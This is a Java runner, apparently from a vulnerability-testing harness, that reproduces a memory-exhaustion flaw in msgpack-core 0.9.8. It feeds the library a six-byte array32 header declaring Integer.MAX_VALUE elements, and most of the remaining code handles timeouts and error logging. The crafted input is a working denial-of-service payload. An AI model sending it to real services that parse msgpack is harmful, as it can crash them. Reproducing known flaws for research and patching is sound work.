package io.github.ssc_fort.pov.msgpack;

/**
 * Standalone runner for the big-length-array PoV (org.msgpack:msgpack-core:0.9.8). TTT-informed: the analysis flagged the recursive
 * traversal org.msgpack.value.impl.ImmutableArrayValueImpl.appendString / toJson (recursive Value tree). Escalates depth until (1) StackOverflowError, (2) OutOfMemoryError (uncaught),
 * or (3) the {@link #TIMEOUT_MILLIS} watchdog. Run: mvn -q compile exec:java
 */
public final class Main {
    public static final long TIMEOUT_MILLIS = 60_000; // one minute

    private Main() {}

    static volatile int curLevel = 0;
    static volatile String errType = null;     // FQN of the FIRST caught exception
    static volatile int errLevel = 0;          // level at which it was first seen
    static volatile String errPhase = null;    // "generation" or "consumption"
    static volatile String errStack = null;    // bounded stacktrace of the first caught exception
    static volatile boolean anySuccess = false;

    // A stacktrace bounded to 30 frames (+ cause head). A deep-recursion exception can carry tens of
    // thousands of frames; printing it whole floods the log and gets shredded by run-all-povs' tail
    // cap. Bounding guarantees the trace is small enough to always survive.
    static String boundedStack(Throwable t) {
        StringBuilder sb = new StringBuilder(String.valueOf(t));
        StackTraceElement[] st = t.getStackTrace();
        int lim = Math.min(st.length, 30);
        for (int i = 0; i < lim; i++) sb.append("\n\tat ").append(st[i]);
        if (st.length > lim) sb.append("\n\t... ").append(st.length - lim).append(" more frame(s)");
        Throwable c = t.getCause();
        if (c != null) sb.append("\nCaused by: ").append(c);
        return sb.toString();
    }

    // Remember the FIRST caught exception so reportEndState() can always re-emit it.
    static void recordError(String phase, int level, Throwable e) {
        if (errType == null) { errType = e.getClass().getName(); errLevel = level; errPhase = phase; errStack = boundedStack(e); }
    }

    // Re-emitted at the very end (by the watchdog) so it ALWAYS survives run-all-povs's tail cap: the
    // reached level, the first exception's bounded stacktrace, and a classifier line. Whenever ANY
    // exception occurred it is reported here -- as `other error:` if no level ever consumed cleanly
    // (=> other-error verdict), else as `note:` (verdict stays timeout/crash, but the exception that
    // ended escalation is still visible and drives review).
    static void reportEndState() {
        System.out.println("reached level " + curLevel);
        if (errType != null) {
            System.out.println("--- other exception stacktrace started here --- ");
            System.out.println("at input level " + errLevel + " (" + errPhase + ")");
            System.out.println(errStack);
            System.out.println("--- other exception stacktrace ends here --- ");
            if (!anySuccess)
                System.out.println("other error: " + errType + " (first seen at level " + errLevel + ", " + errPhase + ")");
            else
                System.out.println("note: " + errType + " first seen at level " + errLevel + " (" + errPhase + "); earlier level(s) consumed cleanly");
        }
        System.out.flush();
    }

    public static void main(String[] args) {
        // allocation-free hard kill: fires at TIMEOUT+3s even if the watchdog's own println cannot
        // allocate under a heap/GC explosion or a blocked stdout pipe.
        Thread killer = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS + 3_000L); } catch (InterruptedException e) { return; }
            Runtime.getRuntime().halt(3);
        }, "killer");
        killer.setDaemon(true); killer.start();

        Thread watchdog = new Thread(() -> {
            try { Thread.sleep(TIMEOUT_MILLIS); } catch (InterruptedException e) { return; }
            System.out.println("timeout reached"); reportEndState();
            System.out.flush();
            Runtime.getRuntime().halt(3);
        }, "timeout");
        watchdog.setDaemon(true); watchdog.start();

        // an uncaught SOF/OOM (an Error, not an Exception -> not caught below) crashes the JVM; print
        // its FQN (+ bounded stack) reliably at crash time so it survives run-all-povs' tail.
        Thread.setDefaultUncaughtExceptionHandler((thr, t) -> {
            System.out.println("terminal exception: " + t.getClass().getName());
            System.out.println(boundedStack(t));
            System.out.flush();
        });

        java.util.Set<String> reportedExceptions = new java.util.HashSet<>();
        for (int depth = 1; ; depth++) {
            curLevel = depth;
            System.out.printf("input at level %,d started%n", depth); System.out.flush();
            String phase = "generation";
            try {
                long beforeGeneration = System.nanoTime();
                byte[] input = generate(depth);
                long afterGeneration = System.nanoTime();
                phase = "consumption";
                consume(input);
                anySuccess = true;
                long afterConsumption = System.nanoTime();
                System.out.printf("input at level %,d is %,d bytes, generated in %,dms and consumed in %,dms%n",
                        depth, input.length,
                        (afterGeneration - beforeGeneration) / 1000,
                        (afterConsumption - afterGeneration) / 1000);
            } catch (Exception e) {
                // benign per-depth exception in generation OR consumption: capture the first one and
                // print a BOUNDED stacktrace once per distinct type (marker-wrapped, tagged w/ level).
                recordError(phase, depth, e);
                if (reportedExceptions.add(e.getClass().getName())) {
                    System.out.println("--- other exception stacktrace started here --- ");
                    System.out.println("at input level " + depth + " (" + phase + ")");
                    System.out.println(boundedStack(e));
                    System.out.println("--- other exception stacktrace ends here --- ");
                    System.out.flush();
                }
            }
        }
    }

    // generate g(n): array32 header declaring Integer.MAX_VALUE elements, one element byte of data.
    // Constant by design — the cost is in the declared count, not in depth, so there is nothing to
    // escalate.
    //
    // NB: this previously declared 0xffffffff. That is a valid msgpack array32 length (the field is
    // unsigned 32-bit) but does not fit a positive Java int, so msgpack-core rejected the header with
    // MessageSizeException before allocating anything and the instance recorded a domain error.
    // 2147483647 is both valid msgpack and representable, so the allocation is actually attempted.
    // Known upstream as msgpack/msgpack-java#657 (open since 2022-06-22, same
    // packArrayHeader(2147483647) reproducer); the adjacent EXT path was fixed as CVE-2026-21452.
    static byte[] generate(int depth) {
        int declared = Integer.MAX_VALUE;
        return new byte[]{
            (byte) 0xdd,                        // array32, 4-byte big-endian unsigned length follows
            (byte) (declared >>> 24), (byte) (declared >>> 16),
            (byte) (declared >>> 8),  (byte) declared,
            0x00                                // a single element: positive fixint 0
        };
    }

    static void consume(byte[] input) throws Exception {
        org.msgpack.core.MessageUnpacker u = org.msgpack.core.MessagePack.newDefaultUnpacker(input);
        u.unpackValue();
    }
}
